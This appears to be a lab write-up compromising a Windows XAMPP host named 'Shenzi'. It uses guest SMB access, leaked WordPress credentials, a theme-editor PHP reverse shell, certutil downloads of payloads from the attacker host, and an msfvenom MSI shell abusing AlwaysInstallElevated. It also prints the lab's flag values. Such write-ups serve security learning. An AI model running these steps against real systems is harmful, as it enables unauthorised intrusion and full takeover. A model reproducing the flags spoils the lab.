# Shenzi

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.198.55
```

Open ports discovered:

- **21** — FTP (FileZilla ftpd 0.9.41 beta)
- **80** — HTTP (Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6))
    - Additional webpages:
        - http://192.168.198.55/applications.html
        - http://192.168.198.55/dashboard/
        - http://192.168.198.55/img/
        - http://192.168.198.55/Webalizer/
- **135** — MSRPC (Microsoft Windows RPC)
    - `192.168.198.55 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
    - Could not establish null session: STATUS_ACCESS_DENIED
    - Server allows authentication via username 'qnlatgwk' and password ''
- **443** — HTTPS (Apache httpd 2.4.43 ((Win64) OpenSSL/1.1.1g PHP/7.4.6))
    - Seems to be hosting the same webpages as port **80**
- **445** — SMB
- **3306** — MySQL (MariaDB 10.3.24 or later (unauthorized))
    - `mysql-empty-password: Host '192.168.45.226' is not allowed to connect to this MariaDB server`
- **5040**
- **7680**
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

The NetBIOS scan on port **139** disclosed the following operating system information:

```
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: '2004'
OS build: '19041'
```

Explored the SMB shares as `guest`:

```
nxc smb 192.168.198.55 -u guest -p '' --shares
SMB         192.168.198.55  445    SHENZI           [*] Windows 10 / Server 2019 Build 19041 x64 (name:SHENZI) (domain:shenzi) (signing:True) (SMBv1:None)
SMB         192.168.198.55  445    SHENZI           [+] shenzi\guest:
SMB         192.168.198.55  445    SHENZI           [*] Enumerated shares
SMB         192.168.198.55  445    SHENZI           Share           Permissions     Remark
SMB         192.168.198.55  445    SHENZI           -----           -----------     ------
SMB         192.168.198.55  445    SHENZI           IPC$            READ            Remote IPC
SMB         192.168.198.55  445    SHENZI           Shenzi          READ

smbclient //192.168.198.55/Shenzi -U "shenzi/guest%"
smb: \> dir
  .                                   D        0  Thu May 28 11:45:09 2020
  ..                                  D        0  Thu May 28 11:45:09 2020
  passwords.txt                       A      894  Thu May 28 11:45:09 2020
  readme_en.txt                       A     7367  Thu May 28 11:45:09 2020
  sess_klk75u2q4rpgfjs3785h6hpipp      A     3879  Thu May 28 11:45:09 2020
  why.tmp                             A      213  Thu May 28 11:45:09 2020
  xampp-control.ini                   A      178  Thu May 28 11:45:09 2020
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
```

Enumerated users by brute-forcing RIDs through SMB:

```
nxc smb 192.168.198.55 -u 'guest' -p '' --rid-brute
SMB         192.168.198.55  445    SHENZI           [*] Windows 10 / Server 2019 Build 19041 x64 (name:SHENZI) (domain:shenzi) (signing:True) (SMBv1:None)
SMB         192.168.198.55  445    SHENZI           [+] shenzi\guest:
SMB         192.168.198.55  445    SHENZI           500: SHENZI\Administrator (SidTypeUser)
SMB         192.168.198.55  445    SHENZI           501: SHENZI\Guest (SidTypeUser)
SMB         192.168.198.55  445    SHENZI           503: SHENZI\DefaultAccount (SidTypeUser)
SMB         192.168.198.55  445    SHENZI           504: SHENZI\WDAGUtilityAccount (SidTypeUser)
SMB         192.168.198.55  445    SHENZI           513: SHENZI\None (SidTypeGroup)
SMB         192.168.198.55  445    SHENZI           1002: SHENZI\shenzi (SidTypeUser)
```

Read `passwords.txt`:

```
cat passwords.txt
### XAMPP Default Passwords ###

1) MySQL (phpMyAdmin):

   User: root
   Password:
   (means no password!)

2) FileZilla FTP:

   [ You have to create a new user on the FileZilla Interface ]

3) Mercury (not in the USB & lite version):

   Postmaster: Postmaster (postmaster@localhost)
   Administrator: Admin (admin@localhost)

   User: newuser
   Password: wampp

4) WEBDAV:

   User: xampp-dav-unsecure
   Password: ppmax2011
   Attention: WEBDAV is not active since XAMPP Version 1.7.4.
   For activation please comment out the httpd-dav.conf and
   following modules in the httpd.conf

   LoadModule dav_module modules/mod_dav.so
   LoadModule dav_fs_module modules/mod_dav_fs.so

   Please do not forget to refresh the WEBDAV authentification (users and passwords).

5) WordPress:

   User: admin
   Password: FeltHeadwallWight357
```

There might be a WordPress installation, but the directory is unknown.

Performed directory busting with other wordlists to try and find the WordPress web page:

```
feroxbuster -u http://192.168.198.55 -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x "txt,html,php,asp,aspx,jsp" -k -e

feroxbuster -u http://192.168.198.55 -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/combined_words.txt -x "txt,html,php,asp,aspx,jsp" -k -e
```

Additional webpages discovered:

- http://192.168.198.55/dashboard/docs/
- http://192.168.198.55/dashboard/javascripts/

No WordPress sites were found.

A WordPress site was eventually found at `http://192.168.198.55/shenzi` — the tip is to try out any useful keywords that have been identified so far to discover directories, usernames, or passwords.

Logged in as `admin` at `http://192.168.198.55/shenzi/wp-login.php` using the credentials `admin:FeltHeadwallWight357`.

Modified the Twenty Twenty theme's `404.php` page to a PHP reverse shell via `http://192.168.198.55/shenzi/wp-admin/theme-editor.php?file=404.php&theme=twentytwenty`, then browsed to `http://192.168.198.55/shenzi/wp-content/themes/twentytwenty/404.php` and caught the reverse shell with `penelope`:

```
C:\xampp\htdocs\shenzi\wp-content\themes\twentytwenty>whoami
shenzi\shenzi
```

Retrieved the `local.txt` flag:

```
C:\xampp\htdocs\shenzi\wp-content\themes\twentytwenty>cd C:\Users\shenzi\Desktop
C:\Users\shenzi\Desktop>type local.txt
e1898a0f1cce20935dbac4c91ab58e62
```

## Privilege escalation

Uploaded `winPEASany.exe` to the target:

```
C:\Users\shenzi\Desktop>certutil -urlcache -split -f http://192.168.45.226:9001/windows/enum/winPEASany.exe
```

Ran `winPEASany.exe` to enumerate privilege escalation vectors:

```
C:\Users\shenzi\Desktop>winPEASany.exe
```

Important finding — the `AlwaysInstallElevated` policy is enabled for both `HKLM` and `HKCU`:

```
����������͹ Checking AlwaysInstallElevated (T1548.002)
�  https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#alwaysinstallelevated
    HKLM policy value: 1
    HKCU policy value: 1
    Both AlwaysInstallElevated policy values are 1: review elevated MSI installation for this user (value types and effective policy are unverified).
```

The binaries in `C:\xampp` also seem to be vulnerable to binary hijacking, but they are owned and executed by the `shenzi` user, so there is no privilege escalation for this vector.

Built an MSI reverse shell payload:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.226 LPORT=4444 -f msi -o rev_shell.msi
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of msi file: 159744 bytes
Saved as: shell.msi
```

Uploaded the MSI reverse shell payload, installed it as `SYSTEM`, and caught the reverse shell with `penelope`:

```
C:\Users\shenzi\Desktop>certutil -urlcache -split -f http://192.168.45.226:9001/windows/shells/rev_shell.msi
C:\Users\shenzi\Desktop>msiexec /quiet /qn /i rev_shell.msi

# penelope
C:\WINDOWS\system32>whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
296858765aeb46214181942d6c358843
```
